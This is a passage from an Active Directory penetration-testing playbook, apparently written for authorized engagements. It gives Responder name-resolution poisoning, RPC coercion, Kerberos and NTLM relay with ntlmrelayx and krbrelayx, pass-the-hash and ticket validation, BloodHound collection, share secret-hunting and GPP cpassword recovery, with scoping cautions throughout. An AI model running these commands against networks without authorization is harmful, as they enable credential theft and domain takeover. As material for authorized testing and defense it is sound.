Demonstrate that fallback resolution can be poisoned and causes clients to authenticate to an attacker-controlled service.

**Prerequisites**

A scoped source segment/allow-list, capture listener and bounded runtime. Review Responder.conf and active services before starting.

**Commands**

_Responder active_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>sudo python3 Responder.py -I '&#x3C;interface>' -v
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                                                         |
| ------------- | ------------------------------------------------------------------------------- |
| -I            | Network interface on which Responder listens.                                   |
| -v            | Verbose output, useful for preserving request/capture context.                  |
| -A / –analyze | Passive analysis mode; observe name-resolution requests without poisoning them. |

**Interpretation**

Captured NetNTLM material is an offline cracking artifact. Relay uses the live authentication exchange; a saved response cannot simply be replayed against an unrelated server challenge. Do not call it an NT hash; it is a challenge/response artifact.

**If unsuccessful**

No captured authentication. Stop after the agreed observation period and use targeted coercion/relay posture checks.

**Finding logic**

Name-resolution poisoning exposure becomes materially reportable when authentication can be captured or relayed; identify the exact protocol and source host.

**Next**

* [AD-NTLM-04](active-directory-penetration-testing-playbook.md#ad-ntlm-04) — relay if compatible target exists
* [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01) — offline cracking of NetNTLMv1/v2 when authorized

**Alternative branch**

* [AD-NTLM-03](active-directory-penetration-testing-playbook.md#ad-ntlm-03) — targeted coercion

**Operational notes**

* Basic poisoning does not require WPAD or DHCP modes. `-w`, `-P`, `-d` and `--dhcpv6` enable distinct behaviors with different impact; use them only when the specific technique is approved and verify the installed `Responder.py -h`/`Responder.conf` first.

**Reference**

* [https://github.com/lgandx/Responder](https://github.com/lgandx/Responder)

#### AD-NTLM-03 — Coercion surface discovery <a href="#ad-ntlm-03-coercion-surface-discovery" id="ad-ntlm-03-coercion-surface-discovery"></a>

**Status:** `CURRENT`

**Entry state:** S1 or S4\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `MEDIUM`

**Goal**

Identify RPC/HTTP mechanisms that can force a machine or service to authenticate to an operator-controlled listener.

**Prerequisites**

A target allow-list and reachable RPC services; authentication requirements differ by coercion method. Discovery is not proof of a delivered authentication.

**Commands**

_Coercer scan_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>coercer scan -t '&#x3C;target>' -u '&#x3C;user>' -p '&#x3C;password>' -d '&#x3C;domain>'
</code></pre></td></tr></tbody></table>

_NetExec coerce module discovery_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M coerce_plus
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter       | Meaning                                                                                    |
| --------------- | ------------------------------------------------------------------------------------------ |
| scan            | Use Coercer discovery/scan workflow; exact verbs vary by release, verify `coercer --help`. |
| -t              | Target host.                                                                               |
| -u / -p / -d    | Authentication context.                                                                    |
| -M coerce\_plus | Run NetExec coercion-check module when present in installed release.                       |

**Interpretation**

A reachable coercion method is an **authentication-source primitive**. Pair it with a separately validated relay destination; do not fire indiscriminately at production servers.

**If unsuccessful**

The tested coercion methods were unavailable/blocked for this target/context. Continue other source systems and non-NTLM paths.

**Finding logic**

A coercion primitive alone may be informational; combined with relayable authentication and privilege impact it becomes a clear attack path.

**Next**

* [AD-NTLM-04](active-directory-penetration-testing-playbook.md#ad-ntlm-04) — choose a relay destination
* [AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04) — evaluate AD CS HTTP endpoints
* [AD-NTLM-05](active-directory-penetration-testing-playbook.md#ad-ntlm-05) — LDAP protections

**Alternative branch**

* [AD-KRB-04](active-directory-penetration-testing-playbook.md#ad-krb-04) / [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) / [AD-ADCS-01](active-directory-penetration-testing-playbook.md#ad-adcs-01) authenticated branches

**Reference**

* [https://github.com/p0dalirius/Coercer](https://github.com/p0dalirius/Coercer)
* [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)

### 8. Authentication relay decision tree <a href="#id-8-authentication-relay-decision-tree" id="id-8-authentication-relay-decision-tree"></a>

#### AD-KRB-RELAY-01 — Kerberos relay and WebDAV/WebClient prerequisites <a href="#ad-krb-relay-01-kerberos-relay-and-webdav-webclient-prerequisites" id="ad-krb-relay-01-kerberos-relay-and-webdav-webclient-prerequisites"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `MEDIUM` for discovery / `HIGH` for active relay

**Goal**

Identify whether a Kerberos-authentication source can be relayed to a matching service hostname and whether Windows WebClient/WebDAV provides a useful authentication trigger in a specific attack path. Kerberos relay is not interchangeable with NTLM relay: SPN, hostname and service matching rules are central to whether the path works.

**Prerequisites**

A specific Kerberos trigger, compatible SPN/hostname path and relay destination. WebClient presence alone does not establish these conditions.

**Commands**

_Check the NetExec WebDAV module on an authenticated target_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M webdav
</code></pre></td></tr></tbody></table>

_Review the installed krbrelayx mode/options_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 krbrelayx.py -h
</code></pre></td></tr></tbody></table>

_Controlled LDAP destination with automatic escalation/dumping disabled_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 krbrelayx.py -t 'ldap://&#x3C;target_fqdn>' --no-dump --no-da --no-acl
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter    | Meaning                                                                                                       |
| ------------ | ------------------------------------------------------------------------------------------------------------- |
| -M webdav    | Run the installed NetExec WebDAV/WebClient discovery module.                                                  |
| -t / –target | krbrelayx target URL/hostname. Kerberos targets must be hostnames rather than arbitrary IP-only destinations. |
| –no-dump     | Disable automatic LDAP information dumping.                                                                   |
| –no-da       | Disable automatic Domain Admin modification.                                                                  |
| –no-acl      | Disable automatic ACL escalation.                                                                             |

**Interpretation**

A running/reachable WebClient or another Kerberos-authentication source is only a prerequisite. A complete primitive requires a compatible trigger, SPN/hostname conditions, a relay destination and an identity whose resulting authorization is useful.

**If unsuccessful**

The tested WebDAV/WebClient or Kerberos relay prerequisite was unavailable in this context. Continue NTLM relay, delegation, ACL and AD CS branches rather than trying to force a protocol downgrade.

**Additional evidence**

* authentication source and protocol
* source identity expected/observed
* SPN/hostname used
* relay destination and service
* WebClient/WebDAV state when relevant
* resulting authenticated identity and authorization

**Finding logic**

Do not report “WebDAV enabled” or “Kerberos relay possible” without the conditions that make the path security-relevant. Report the underlying name/SPN/control weakness and demonstrated authorization impact.

**Next**

* Prove the minimum useful authorization on the relay destination.
* Feed any new primitive into [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) / [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) / [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) as appropriate.

**Reference**

* [https://github.com/dirkjanm/krbrelayx](https://github.com/dirkjanm/krbrelayx)
* [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)

#### AD-NTLM-04 — Build relay source/destination compatibility matrix <a href="#ad-ntlm-04-build-relay-source-destination-compatibility-matrix" id="ad-ntlm-04-build-relay-source-destination-compatibility-matrix"></a>

**Status:** `CURRENT`

**Entry state:** S1–S4\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW`

**Goal**

Do not launch relay blindly. Determine source protocol, destination service, signing/channel-binding requirements, identity privilege and expected action.

**Prerequisites**

Source/destination inventory and separate observations for protocol protections and identity rights.

**Build the matrix from existing evidence**

* SMB destination candidates: [AD-SMB-01](active-directory-penetration-testing-playbook.md#ad-smb-01), using `evidence/relay/smb.txt`.
* LDAP signing and LDAPS channel binding: [AD-NTLM-05](active-directory-penetration-testing-playbook.md#ad-ntlm-05).
* AD CS enrollment endpoints/templates: [AD-ADCS-01](active-directory-penetration-testing-playbook.md#ad-adcs-01) and [AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04).
* Source protocol, identity, trigger and destination authorization: record one row per viable combination.

| Source / trigger | Incoming protocol / identity         | Destination    | Required protection state                                      | Intended proof           |
| ---------------- | ------------------------------------ | -------------- | -------------------------------------------------------------- | ------------------------ |
| Recorded source  | NTLM or Kerberos; observed principal | Exact endpoint | Signing, channel binding, EPA or service-specific requirements | Minimal permitted action |

**Interpretation**

You have at least one plausible `(authentication source → relay destination → useful action)` tuple. Record it explicitly before exploitation.

**If unsuccessful**

No compatible relay route was identified. Mark relay tested and continue Kerberos/ACL/delegation/AD CS paths rather than weakening the target to make relay work.

**Finding logic**

The matrix itself is analysis. Report the underlying missing protection and the demonstrated impact.

**Next**

* Use the minimum-impact relay action that proves privilege
* [AD-NTLM-06](active-directory-penetration-testing-playbook.md#ad-ntlm-06)/07/[AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04) depending on destination

**Operational notes**

* SMB signing required blocks ordinary SMB relay to that host; it says nothing about LDAP/HTTP/ICPR/MSSQL targets.
* LDAP signing and channel binding are distinct controls; LDAPS plus channel binding affects relay viability differently from plain LDAP.

#### AD-NTLM-05 — LDAP signing, LDAPS channel binding and NTLM relay protection <a href="#ad-ntlm-05-ldap-signing-ldaps-channel-binding-and-ntlm-relay-protection" id="ad-ntlm-05-ldap-signing-ldaps-channel-binding-and-ntlm-relay-protection"></a>

**Status:** `CURRENT`

**Entry state:** S1–S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Determine whether LDAP/LDAPS authentication protections prevent NTLM relay to directory services. Keep LDAP signing and LDAP channel binding conceptually separate.

**Prerequisites**

Reachable LDAP/LDAPS endpoints; record failed or ambiguous posture probes rather than treating every banner as a definitive policy read.

**Commands**

_NetExec host posture_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

In current NetExec releases, the LDAP host banner performs built-in checks for LDAP signing and LDAPS channel binding. Record both values independently.

_Additional channel-binding validation when the installed release provides the module_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M ldap-checker
</code></pre></td></tr></tbody></table>

_Inspect installed module options_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap -M ldap-checker --options
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter         | Meaning                                                                                                                                                                 |
| ----------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `ldap`            | Select NetExec’s LDAP protocol. Current releases expose signing/channel-binding posture in the host banner.                                                             |
| `-M ldap-checker` | Run the additional LDAP checker module when present. Current NetExec documentation describes it as a channel-binding check; do not rely on it as the sole signing test. |
| `--options`       | Show module-specific options for the installed NetExec release.                                                                                                         |

**Interpretation**

A configuration that permits relay-compatible NTLM binding is a destination candidate. The final exploitability still depends on the incoming authentication type and what the relayed identity may modify.

**If unsuccessful**

Required signing/channel binding or NTLM restrictions can remove LDAP/LDAPS as a relay destination while leaving other relay destinations unaffected.

**Additional evidence**

* DC/FQDN
* LDAP and LDAPS reachability
* signing assessment
* channel-binding assessment
* NTLM restriction observations
* tool/version

**Finding logic**

Report the specific missing protection and demonstrated consequence. Do not state that “LDAP signing disabled” automatically means Domain Admin compromise.

**Next**

* [AD-NTLM-07](active-directory-penetration-testing-playbook.md#ad-ntlm-07) — controlled LDAP/LDAPS relay proof.
* Map the relayed identity’s exact writable objects before making changes.

**Alternative branch**

* [AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04) — check AD CS relay destinations.
* [AD-NTLM-06](active-directory-penetration-testing-playbook.md#ad-ntlm-06) — SMB relay destinations where signing is not required.
* Continue Kerberos and directory-object paths.

**Reference**

* [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)
* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-NTLM-06 — SMB relay with ntlmrelayx <a href="#ad-ntlm-06-smb-relay-with-ntlmrelayx" id="ad-ntlm-06-smb-relay-with-ntlmrelayx"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `ACCESS`\
**Risk of execution:** `HIGH`

**Goal**

Relay captured/coerced NTLM authentication to an SMB destination that does not require signing and prove the minimum authorized impact.

**Prerequisites**

Live relay-compatible NTLM authentication, a non-signing SMB destination, a scoped listener and known useful destination rights for the incoming identity.

**Commands**

_Relay to allow-listed targets_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-ntlmrelayx -tf evidence/relay/smb.txt -smb2support -socks
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter    | Meaning                                                                                                        |
| ------------ | -------------------------------------------------------------------------------------------------------------- |
| -tf          | Read destination targets from a file.                                                                          |
| -smb2support | Enable SMB2 support in ntlmrelayx.                                                                             |
| -socks       | Expose successful authenticated sessions through the SOCKS server rather than immediately executing a command. |

**Interpretation**

A successful relay proves that the source identity can be authenticated to the destination. Determine effective privilege before any command execution.

**If unsuccessful**

Failure can result from signing, identity authorization, NTLM restrictions, EPA/channel binding, session state or target incompatibility.

**Finding logic**

Demonstrated NTLM relay is a strong finding. Report source mechanism, destination weakness, relayed identity and achieved privilege separately.

**Next**

* If SOCKS session is low privilege: enumerate only
* If administrative: prove one minimal-impact action and stop
* Return new access/credential state to [AD-BH-01](active-directory-penetration-testing-playbook.md#ad-bh-01)

**Alternative branch**

* Re-evaluate source/destination compatibility
* Do not repeatedly coerce production hosts

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-NTLM-07 — LDAP/LDAPS relay impact <a href="#ad-ntlm-07-ldap-ldaps-relay-impact" id="ad-ntlm-07-ldap-ldaps-relay-impact"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `HIGH`

**Goal**

Assess whether a relayed identity can perform a useful LDAP write such as RBCD, group modification or shadow credentials.

**Prerequisites**

Live compatible NTLM authentication and LDAP/LDAPS protection conditions that permit relay. Source protocol, MIC and channel binding can independently block the path.

**Commands**

_Authentication-only baseline with automatic LDAP dumping and escalation disabled_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-ntlmrelayx -t 'ldaps://&#x3C;dc_fqdn>' -smb2support --no-dump --no-da --no-acl
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                                                                        |
| --------- | ------------------------------------------------------------------------------------------------------------------------------ |
| -t        | Single relay destination URI.                                                                                                  |
| –no-dump  | Disable automatic directory-information dumping; this is not a universal disable switch for every optional collection feature. |
| –no-da    | Disable automatic Domain Admin group escalation.                                                                               |
| –no-acl   | Disable automatic ACL escalation.                                                                                              |

**Interpretation**

Successful relayed LDAP authentication proves acceptance of this source/protocol combination; it does not prove a useful write. This command does not open an interactive shell. If an interactive proof is required, select `--interactive` deliberately and preserve the resulting session identity and exact operation. Do not feed only a captured NetNTLM string into this flow.

**If unsuccessful**

Signing/channel binding/NTLM policy or identity rights prevented useful relay.

**Finding logic**

LDAP relay exposure is best reported with the actual writable object/action and resulting privilege path.

**Next**

* [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04) — RBCD if computer object is writable
* [AD-ACL-03](active-directory-penetration-testing-playbook.md#ad-acl-03) — shadow credentials if KeyCredentialLink is writable
* [AD-ACL-02](active-directory-penetration-testing-playbook.md#ad-acl-02) — group/ACL rights where authorized

**Alternative branch**

* [AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04) — AD CS web relay
* Continue non-relay branches

**Operational notes**

* Avoid ntlmrelayx automatic escalation switches on production unless the engagement explicitly requires them; controlled manual proof produces cleaner evidence.

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

### 9. Validate every obtained credential <a href="#id-9-validate-every-obtained-credential" id="id-9-validate-every-obtained-credential"></a>

#### AD-AUTH-01 — Credential validation and privilege tagging <a href="#ad-auth-01-credential-validation-and-privilege-tagging" id="ad-auth-01-credential-validation-and-privilege-tagging"></a>

**Status:** `CURRENT`

**Entry state:** S3 or S6\
**Result type:** `ACCESS`\
**Risk of execution:** `LOW`

**Goal**

Validate a password/hash/ticket/certificate against the minimum number of protocols and tag the identity with actual privilege instead of assuming it.

**Prerequisites**

Known credential type and source principal; a single approved target appropriate to that identity and protocol.

**Commands**

_Password SMB_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

_NT hash SMB_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -H '&#x3C;nt_hash>'
</code></pre></td></tr></tbody></table>

_Kerberos SMB_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>KRB5CCNAME='&#x3C;ticket.ccache>' nxc smb '&#x3C;target_fqdn>' -k --use-kcache
</code></pre></td></tr></tbody></table>

_WinRM_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc winrm '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter   | Meaning                                                         |
| ----------- | --------------------------------------------------------------- |
| -H          | Use an NT hash rather than cleartext password.                  |
| -k          | Use Kerberos authentication.                                    |
| –use-kcache | Use Kerberos tickets from the credential cache where supported. |

**Interpretation**

Record protocol-specific access and whether NetExec marks administrative rights. A credential valid on one protocol does not automatically imply another.

**If unsuccessful**

A failed protocol can be disabled or restricted even when credentials are correct. Validate against DC Kerberos/LDAP or another known service before calling the credential invalid.

**Next**

* [AD-BH-01](active-directory-penetration-testing-playbook.md#ad-bh-01)
* [AD-SHARE-01](active-directory-penetration-testing-playbook.md#ad-share-01)
* [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01)
* [AD-ADCS-01](active-directory-penetration-testing-playbook.md#ad-adcs-01)
* [AD-DELEG-01](active-directory-penetration-testing-playbook.md#ad-deleg-01)

**Alternative branch**

* Check domain format, DNS, clock skew, account restrictions and allowed logon types

### 10. BloodHound and graph-based attack-path analysis <a href="#id-10-bloodhound-and-graph-based-attack-path-analysis" id="id-10-bloodhound-and-graph-based-attack-path-analysis"></a>

#### AD-BH-01 — Collect BloodHound data <a href="#ad-bh-01-collect-bloodhound-data" id="ad-bh-01-collect-bloodhound-data"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW` for DC-only collection; `MEDIUM` for broad host/session collection

**Goal**

Build a graph of group membership, sessions, local admin relationships, ACLs, delegation, trusts and other attack edges.

**Prerequisites**

Valid domain identity, working DNS/LDAP and a collector compatible with the deployed BloodHound edition. Remote host/session collection has additional connectivity and access requirements.

Install the CE ingestor package `bloodhound-ce` for the shown `bloodhound-ce-python` command. The legacy `bloodhound` package exposes `bloodhound-python`; do not silently substitute its output into a CE workflow. Use a SharpHound build supported by the deployed CE version.

**Commands**

_SharpHound from Windows_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>SharpHound.exe -c DCOnly --outputdirectory . --zipfilename bloodhound.zip
</code></pre></td></tr></tbody></table>

_BloodHound.py Community Edition collector_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>bloodhound-ce-python -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -ns '&#x3C;dc_ip>' -c DCOnly --zip
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter               | Meaning                                                                                                                                               |
| ----------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------- |
| -c / –collectionmethods | Select collection methods. `DCOnly` starts with DC data; add host/session methods for the approved host set. Collector method sets are not identical. |
| –outputdirectory        | SharpHound output path.                                                                                                                               |
| –zipfilename            | Name the SharpHound ZIP.                                                                                                                              |
| -ns                     | DNS server used by BloodHound.py.                                                                                                                     |
| –zip                    | Package BloodHound.py results.                                                                                                                        |

**Interpretation**

Import results and tag the current controlled principal(s) using the deployed CE interface. `DCOnly` omits host-derived session/local-access observations; collect those separately when required. Search shortest paths to high-value groups/hosts, but also inspect individual edge semantics and freshness.

**If unsuccessful**

Collector failure is usually DNS/auth/connectivity/permissions or collection-method specific. A failed collector does not mean the graph has no path.

**Finding logic**

A BloodHound path is not automatically a finding; each edge must be validated and translated into the underlying misconfiguration.

**Next**

* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) — triage high-value paths
* [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01)
* [AD-DELEG-01](active-directory-penetration-testing-playbook.md#ad-deleg-01)
* [AD-LAPS-01](active-directory-penetration-testing-playbook.md#ad-laps-01)

**Alternative branch**

* Collect LDAP-only data
* Use SharpHound from a joined workstation if remote collection is restricted

**Operational notes**

* BloodHound data can contain sensitive relationship and session information; protect it as engagement evidence.

**Reference**

* [https://bloodhound.specterops.io](https://bloodhound.specterops.io/)
* [https://github.com/SpecterOps/SharpHound](https://github.com/SpecterOps/SharpHound)

#### 10.1 BloodHound triage order <a href="#id-10-1-bloodhound-triage-order" id="id-10-1-bloodhound-triage-order"></a>

* Mark every compromised principal and host as owned.
* Find shortest paths from owned principals to Domain Admins, Enterprise Admins, DCs, PKI/CA servers and tier-0 management systems.
* Inspect outbound object-control edges from owned principals: GenericAll, GenericWrite, WriteDACL, WriteOwner, AddMember, ForceChangePassword, AddKeyCredentialLink, AddAllowedToAct, GPO-control edges, LAPS/gMSA read rights.
* Inspect delegation edges and computer-account creation possibilities.
* Inspect local administrator paths to servers that hold privileged sessions or deployment credentials.
* Validate every promising edge with a native/LDAP query before exploiting it; stale graph data is common.

#### AD-BH-02 — Validate and prioritize BloodHound attack paths <a href="#ad-bh-02-validate-and-prioritize-bloodhound-attack-paths" id="ad-bh-02-validate-and-prioritize-bloodhound-attack-paths"></a>

**Status:** `CURRENT`

**Entry state:** S4–S8\
**Result type:** `ATTACK PATH`\
**Risk of execution:** `LOW`

**Goal**

Turn graph edges into a short list of technically valid, testable paths. BloodHound is a relationship engine; it is not proof that every edge is currently exploitable.

**Prerequisites**

Current collection and a correctly identified controlled principal/host. Record collection timestamp and missing datasets.

**Commands**

Use BloodHound CE queries and the object details pane to inspect shortest paths, outbound object control and high-value targets; names such as owned/compromised and high value/tier zero vary with the CE interface. Validate important LDAP rights separately with the relevant ACL section before changing anything.

**Parameters**

| Parameter  | Meaning                                                                                           |
| ---------- | ------------------------------------------------------------------------------------------------- |
| Owned      | Mark only principals/hosts actually controlled during the engagement.                             |
| High Value | Treat as triage metadata; verify why the object is security-critical in this environment.         |
| Edge       | A relationship with specific semantics and prerequisites; read the edge documentation before use. |

**Interpretation**

A graph path is a hypothesis composed of concrete edges. It becomes an attack path only after the relevant edges are current, reachable and usable by the owned principal.

**If unsuccessful**

No path in the current collection can mean genuinely good separation, incomplete collection, stale data, missing domains or an unmarked owned principal.

**Additional evidence**

* start principal
* target principal/host/group
* ordered edge list
* collection timestamp
* manual validation for each security-relevant edge
* screenshot/export only where useful to explain the path

**Finding logic**

Do not report “BloodHound found a path” as the root cause. Report the misconfigured ACL, delegation, local-admin assignment, session/tier problem, certificate template or other underlying edge.

**Next**

* Validate the first actionable edge in the corresponding chapter.
* Stop traversing once sufficient business/security impact is proven.
* Re-run graph analysis after gaining a new identity or host.

**Alternative branch**

* Check collection completeness and DNS/domain coverage.
* Continue independent AD CS, SCCM, MSSQL, shares and host-local branches.

**Reference**

* [https://bloodhound.specterops.io](https://bloodhound.specterops.io/)

### 11. Shares, SYSVOL and exposed secrets <a href="#id-11-shares-sysvol-and-exposed-secrets" id="id-11-shares-sysvol-and-exposed-secrets"></a>

#### AD-SHARE-01 — Authenticated SMB share inventory and targeted secret search <a href="#ad-share-01-authenticated-smb-share-inventory-and-targeted-secret-search" id="ad-share-01-authenticated-smb-share-inventory-and-targeted-secret-search"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Locate business/deployment shares and identify exposed credentials, scripts, configs, backups and key material without indiscriminate downloading.

**Prerequisites**

A valid identity, selected SMB targets and a bounded share/path search scope.

**Commands**

_Share listing_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;CIDR>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --shares --no-write-check
</code></pre></td></tr></tbody></table>

_Inventory paths in one selected share_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --spider '&#x3C;share>' --depth 3
</code></pre></td></tr></tbody></table>

_Interactive client_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>smbclient '//&#x3C;target>/&#x3C;share>' -U '&#x3C;domain>/&#x3C;user>'
</code></pre></td></tr></tbody></table>

For whole-host metadata inventory, `spider_plus` is an alternative and scans all readable shares; its exclusion option in NetExec 1.5.1 is `EXCLUDE_FILTER`, not `EXCLUDE_DIR`. It does not search file contents by default. Keep the selected-share example as the normal starting point. Use `--content` with a bounded path/pattern only when content inspection is required.

**Parameters**

| Parameter | Meaning                                                                                  |
| --------- | ---------------------------------------------------------------------------------------- |
| –shares   | List shares and readable access; write access is not tested when –no-write-check is set. |
| –spider   | Select a share for the built-in spider.                                                  |
| –depth    | Bound recursion depth for the built-in spider.                                           |

**Interpretation**

Readable deployment/config/backup files may yield credentials or architecture information. Writable shares may enable a separate coercion or execution path only if a consuming workflow exists.

**If unsuccessful**

No useful accessible shares for this credential. Repeat only when privilege state changes.

**Finding logic**

Report excessive share access or exposed secrets, not merely the existence of common administrative shares.

**Next**

* Add recovered credential/key/PFX to credential inventory
* If write access: identify actual consumer before any payload placement
* [AD-GPP-01](active-directory-penetration-testing-playbook.md#ad-gpp-01) for SYSVOL cpassword

#### AD-GPP-01 — Legacy Group Policy Preferences cpassword <a href="#ad-gpp-01-legacy-group-policy-preferences-cpassword" id="ad-gpp-01-legacy-group-policy-preferences-cpassword"></a>

**Status:** `LEGACY`

**Entry state:** S4\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Check SYSVOL for legacy GPP XML containing reversible `cpassword` values.

**Prerequisites**

Readable SYSVOL, or a scoped offline copy whose source and timestamp are known.

**Commands**

_Impacket_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-Get-GPPPassword '&#x3C;domain>/&#x3C;user>:&#x3C;password>@&#x3C;dc_fqdn>'
</code></pre></td></tr></tbody></table>

_Search SYSVOL_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>grep -Rni "cpassword" '&#x3C;mounted_sysvol_path>'
</code></pre></td></tr></tbody></table>

**Interpretation**

Recovered `cpassword` material can be decrypted because the AES key is public. Treat the recovered password as a credential and determine scope of reuse.

**If unsuccessful**

No legacy cpassword material in accessible SYSVOL.

**Finding logic**

Any recoverable GPP password is reportable and often high impact depending on the affected identity.

**Next**

* Validate recovered identity
* Re-run BloodHound as the new principal

**Alternative branch**

* Continue other secret sources

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

### 12. ACL / ACE abuse decision tree <a href="#id-12-acl-ace-abuse-decision-tree" id="id-12-acl-ace-abuse-decision-tree"></a>

